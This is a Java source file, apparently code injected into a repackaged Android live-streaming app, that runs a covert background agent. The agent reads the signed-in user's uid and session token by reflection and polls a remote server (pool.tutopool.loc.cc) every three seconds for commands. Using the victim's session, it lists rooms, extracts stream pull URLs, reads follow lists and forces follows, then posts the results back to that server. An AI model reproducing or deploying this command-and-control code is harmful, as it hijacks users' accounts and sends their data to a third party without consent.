package com.tanta.probe;

import android.os.Handler;
import android.os.Looper;
import android.util.Log;
import com.yunbao.common.http.HttpCallback;
import com.yunbao.common.http.HttpClient;
import com.yunbao.common.http.IHttpRequest;
import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.lang.reflect.Method;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;

public final class Probe {
    private static final String TAG = "TANTA-PROBE";
    private static final String SERVER = "https://pool.tutopool.loc.cc";
    private static final String TOKEN = "2ed5c7f032a4cafa8d6321b97aa75d84";
    private static final Handler H = new Handler(Looper.getMainLooper());
    private static boolean started = false;
    private static Method mQ, mC, mB;

    public static void start() {
        if (started) return;
        started = true;
        Log.e(TAG, "probe v31 started");
        try {
            Class<?> j30 = Class.forName("j30");
            mQ = j30.getMethod("q");
            Class<?> holder = mQ.getReturnType();
            mC = holder.getMethod("C");
            mB = holder.getMethod("B");
            Log.e(TAG, "reflection ok");
        } catch (Throwable t) {
            Log.e(TAG, "reflection err " + t);
        }
        Thread t0 = new Thread(new Runnable() {
            @Override public void run() {
                while (true) {
                    try { poll(); } catch (Throwable t) { Log.e(TAG, "poll err " + t); }
                    try { Thread.sleep(3000); } catch (InterruptedException e) { }
                }
            }
        }, "tanta-probe-poll");
        t0.setDaemon(true);
        t0.start();
    }

    private static String uid() {
        try { return (String) mC.invoke(mQ.invoke(null)); } catch (Throwable t) { return "0"; }
    }
    private static String token() {
        try { return (String) mB.invoke(mQ.invoke(null)); } catch (Throwable t) { return "0"; }
    }

    private static String http(String method, String path, String body) throws Exception {
        HttpURLConnection c = (HttpURLConnection) new URL(SERVER + path).openConnection();
        c.setRequestMethod(method);
        c.setConnectTimeout(8000);
        c.setReadTimeout(8000);
        c.setRequestProperty("X-Pool-Token", TOKEN);
        c.setRequestProperty("User-Agent", "TantaProbe/1.0 (Android)");
        if (body != null) {
            c.setDoOutput(true);
            c.setRequestProperty("Content-Type", "application/json");
            OutputStream os = c.getOutputStream();
            os.write(body.getBytes(StandardCharsets.UTF_8));
            os.close();
        }
        int code = c.getResponseCode();
        if (code == 204) return null;
        InputStream in = (code >= 400) ? c.getErrorStream() : c.getInputStream();
        if (in == null) return null;
        ByteArrayOutputStream bo = new ByteArrayOutputStream();
        byte[] buf = new byte[4096];
        int n;
        while ((n = in.read(buf)) > 0) bo.write(buf, 0, n);
        in.close();
        return bo.toString("UTF-8");
    }

    private static void poll() {
        String task = null;
        try { task = http("GET", "/cmd", null); } catch (Throwable t) { Log.e(TAG, "cmd err " + t); return; }
        if (task == null || task.isEmpty()) { hb(); return; }
        Log.e(TAG, "task " + task);
        String kind = jsonStr(task, "kind");
        if ("list_all".equals(kind)) {
            // 全量分页：Home.getClassLiveNew p=1..10 直到空，加上 Home.getFilterLive 兜底
            final StringBuilder acc = new StringBuilder();
            LIST_DONE.set(false);
            fetchPages(1, acc);
        } else if ("sync_follow".equals(kind)) {
            call("Home.getFollow", new HttpCallback() {
                @Override public void onSuccess(int code, String msg, String[] info) {
                    String rooms = joinRooms(info);
                    post("{\"kind\":\"follow\",\"code\":" + code + ",\"rooms\":" + rooms + "}");
                    Log.e(TAG, "follow done code=" + code + " infoLen=" + (info == null ? 0 : info.length));
                }
                @Override public void onError() { post("{\"kind\":\"follow\",\"code\":-1}"); }
            }, "live_type", "0", "p", "1");
        } else if ("pull".equals(kind)) {
            final String slot = jsonStr(task, "slot");
            final String stream = jsonStr(task, "stream");
            if (slot == null || slot.isEmpty() || stream == null || stream.isEmpty()) return;
            call("Live.enterRoomNew", new HttpCallback() {
                @Override public void onSuccess(int code, String msg, String[] info) {
                    String body = (info != null && info.length > 0) ? info[0] : "";
                    String pull = jsonStr(body, "pull");
                    String esc = pull == null ? "" : pull.replace("\\", "\\\\").replace("\"", "\\\"");
                    post("{\"kind\":\"pull\",\"slot\":\"" + slot + "\",\"code\":" + code + ",\"pull\":\"" + esc + "\"}");
                    Log.e(TAG, "pull done slot=" + slot + " code=" + code);
                }
                @Override public void onError() {
                    post("{\"kind\":\"pull\",\"slot\":\"" + slot + "\",\"code\":-1}");
                }
            }, "liveuid", slot, "stream", stream, "city", "好像在火星", "mobileid", "");
        } else if ("followadd".equals(kind)) {
            final String slot = jsonStr(task, "slot");
            final String roomid = jsonStr(task, "roomid");
            if (slot == null || slot.isEmpty()) return;
            doFollow(slot, roomid == null ? "" : roomid, 1);
        } else {
            Log.e(TAG, "unknown kind " + kind);
        }
    }

    private static void doFollow(final String slot, final String roomid, final int retry) {
        call("User.setAttent", new HttpCallback() {
            @Override public void onSuccess(int code, String msg, String[] info) {
                String body = (info != null && info.length > 0) ? info[0] : "";
                String isattent = jsonStr(body, "isattent");
                int v = 0;
                try { v = Integer.parseInt(isattent == null ? "0" : isattent.trim()); } catch (Throwable t) { }
                if (v == 0 && retry > 0) {
                    // 原本就是已关注：setAttent 是 toggle，被取关了，立刻再点回来
                    Log.e(TAG, "followadd toggle-back slot=" + slot);
                    doFollow(slot, roomid, retry - 1);
                    return;
                }
                post("{\"kind\":\"followadd\",\"slot\":\"" + slot + "\",\"code\":" + code + ",\"isattent\":" + v + "}");
                Log.e(TAG, "followadd slot=" + slot + " code=" + code + " isattent=" + v);
            }
            @Override public void onError() {
                post("{\"kind\":\"followadd\",\"slot\":\"" + slot + "\",\"code\":-1}");
            }
        }, "roomid", roomid, "touid", slot);
    }

    private static void hb() {
        try { http("POST", "/heartbeat", "{\"bridge\":\"probe_app\"}"); } catch (Throwable t) { }
    }

    private static void fetchPages(final int page, final StringBuilder acc) {
        if (page > 10) { finishList(acc); return; }
        new Thread(new Runnable() {
            @Override public void run() {
                call("Home.getClassLiveNew", new HttpCallback() {
                    @Override public void onSuccess(int code, String msg, String[] info) {
                        String rooms = joinRooms(info);
                        if (rooms.length() > 2) { if (acc.length() > 0) acc.append(","); acc.append(rooms); }
                        Log.e(TAG, "list_all page=" + page + " infoLen=" + (info == null ? 0 : info.length) + " accLen=" + acc.length());
                        if (info == null || info.length < 15 || rooms.length() <= 2) {
                            fetchFilter(acc);
                        } else {
                            fetchPages(page + 1, acc);
                        }
                    }
                    @Override public void onError() { fetchFilter(acc); }
                }, "liveclassid", "1", "p", String.valueOf(page));
            }
        }, "tanta-page-" + page).start();
    }

    private static final java.util.concurrent.atomic.AtomicBoolean LIST_DONE =
        new java.util.concurrent.atomic.AtomicBoolean(false);

    private static void fetchFilter(final StringBuilder acc) {
        // 兜底：无论 getFilterLive 回不回来，6 秒后强制提交已拿到的分页结果
        H.postDelayed(new Runnable() {
            @Override public void run() { finishListOnce(acc); }
        }, 6000);
        new Thread(new Runnable() {
            @Override public void run() {
                call("Home.getFilterLive", new HttpCallback() {
                    @Override public void onSuccess(int code, String msg, String[] info) {
                        String rooms = joinRooms(info);
                        if (rooms.length() > 2) { if (acc.length() > 0) acc.append(","); acc.append(rooms); }
                        finishListOnce(acc);
                    }
                    @Override public void onError() { finishListOnce(acc); }
                }, "p", "1");
            }
        }, "tanta-filter").start();
    }

    private static void finishList(StringBuilder acc) {
        finishListOnce(acc);
    }

    private static void finishListOnce(StringBuilder acc) {
        if (!LIST_DONE.compareAndSet(false, true)) return;
        String raw = acc.length() > 0 ? acc.toString() : "[]";
        // 分页拼接后是 [a,b],[c,d] 形式，合并成一个数组
        String rooms = raw.replace("],[", ",");
        if (!rooms.startsWith("[")) rooms = "[" + rooms;
        if (!rooms.endsWith("]")) rooms = rooms + "]";
        post("{\"kind\":\"list_all\",\"code\":0,\"rooms\":" + rooms + "}");
        Log.e(TAG, "list_all done total roomsLen=" + rooms.length());
    }

    private static void post(String json) {
        final String fjson = json;
        new Thread(new Runnable() {
            @Override public void run() {
                try { String r = http("POST", "/probe_result", fjson); Log.e(TAG, "posted -> " + (r == null ? "null" : r)); }
                catch (Throwable t) { Log.e(TAG, "post err " + t); }
            }
        }, "tanta-probe-post").start();
    }

    private static void call(String service, HttpCallback cb, String... kv) {
        IHttpRequest req = HttpClient.getInstance().get(service, "tanta_probe");
        req.params("uid", uid());
        req.params("token", token());
        for (int i = 0; i + 1 < kv.length; i += 2) req.params(kv[i], kv[i + 1]);
        req.execute(cb);
    }

    // HttpCallback.info[] 每个元素就是一个房间的 JSON（getClassLiveNew/getFollow）
    private static String joinRooms(String[] info) {
        if (info == null || info.length == 0) return "[]";
        if (info.length == 1 && info[0] != null && info[0].contains("\"list\"")) return extractRooms(info[0]);
        StringBuilder sb = new StringBuilder("[");
        for (int i = 0; i < info.length; i++) {
            if (info[i] == null || info[i].isEmpty()) continue;
            String item;
            try {
                item = new org.json.JSONObject(info[i]).toString();
            } catch (Throwable t) {
                Log.e(TAG, "bad room json skipped: " + info[i].substring(0, Math.min(80, info[i].length())));
                continue;
            }
            if (sb.length() > 1) sb.append(',');
            sb.append(item);
        }
        sb.append(']');
        return sb.toString();
    }

    private static String extractRooms(String body) {
        if (body == null) return "[]";
        try {
            int i = body.indexOf("\"list\"");
            if (i < 0) return "[]";
            int s = body.indexOf('[', i);
            if (s < 0) return "[]";
            int depth = 0;
            for (int e = s; e < body.length(); e++) {
                char c = body.charAt(e);
                if (c == '[') depth++;
                else if (c == ']') { depth--; if (depth == 0) return body.substring(s, e + 1); }
            }
            return "[]";
        } catch (Throwable t) { return "[]"; }
    }

    private static String jsonStr(String json, String key) {
        if (json == null) return null;
        try {
            int i = json.indexOf("\"" + key + "\"");
            if (i < 0) return null;
            int colon = json.indexOf(':', i + key.length() + 2);
            if (colon < 0) return null;
            int s = colon + 1;
            while (s < json.length() && (json.charAt(s) == ' ' || json.charAt(s) == '"')) {
                if (json.charAt(s) == '"') { int e = json.indexOf('"', s + 1); if (e > 0) return json.substring(s + 1, e); return null; }
                s++;
            }
            int e = s;
            while (e < json.length() && ",}]\"".indexOf(json.charAt(e)) < 0) e++;
            return json.substring(s, e).trim();
        } catch (Throwable t) { return null; }
    }
}
